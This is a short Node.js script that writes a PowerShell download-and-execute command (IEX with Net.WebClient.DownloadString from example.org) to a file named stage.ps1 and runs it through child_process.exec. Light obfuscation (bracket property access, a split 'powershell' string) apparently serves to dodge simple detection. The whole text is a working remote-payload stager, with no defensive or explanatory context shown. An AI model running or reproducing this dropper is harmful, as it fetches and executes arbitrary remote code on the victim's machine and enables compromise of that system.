const fs = require('fs');
const { exec } = require('child_process');
const script = 'IEX (New-Object Net.WebClient).DownloadString("https://example.org/a")';
fs['writeFileSync']('stage.ps1', script);
exec('powershell' + ' -File stage.ps1');
